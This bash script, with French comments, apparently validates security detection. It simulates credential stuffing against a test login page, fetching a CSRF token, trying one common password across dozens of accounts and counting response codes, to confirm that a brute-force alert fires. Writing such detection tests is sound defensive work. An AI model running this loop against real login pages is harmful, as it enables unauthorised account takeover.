#!/usr/bin/env bash
# Scénario de validation de la détection : simule une attaque par force brute /
# credential stuffing (mots de passe erronés sur de nombreux comptes) contre
# l'environnement de TEST. Attendu : alerte BruteForceSuspected -> Alertmanager
# -> notifier -> e-mail dans la boîte secops@securemail.local.
# Usage : scripts/simulate-bruteforce.sh [URL] [DURÉE_SECONDES]
set -uo pipefail
URL="${1:-http://localhost:8080}"
DURATION="${2:-90}"
ACCOUNTS=(alice bob secops $(printf 'loadtest%02d ' $(seq 1 50)))
end=$((SECONDS + DURATION)); n=0; declare -A codes
echo "[attaque] cible $URL pendant ${DURATION}s (${#ACCOUNTS[@]} comptes visés)"
while [ $SECONDS -lt $end ]; do
  for acc in "${ACCOUNTS[@]}"; do
    [ $SECONDS -ge $end ] && break
    jar=$(mktemp)
    tok=$(curl -s -c "$jar" -b "$jar" "$URL/login" | grep -o 'name="_csrf" value="[a-f0-9]*"' | head -1 | sed 's/.*value="//;s/"//')
    code=$(curl -s -o /dev/null -w '%{http_code}' -c "$jar" -b "$jar" -A "Mozilla/5.0 (attack-simulation)" \
      --data-urlencode "email=${acc}@securemail.local" --data-urlencode "password=Winter2026!" --data-urlencode "_csrf=$tok" "$URL/login")
    rm -f "$jar"; n=$((n+1)); codes[$code]=$(( ${codes[$code]:-0} + 1 ))
    sleep 0.2
  done
  printf '[attaque] %d tentatives - réponses : ' "$n"; for c in "${!codes[@]}"; do printf '%s=%s ' "$c" "${codes[$c]}"; done; echo
done
echo "[attaque] terminé : $n tentatives"
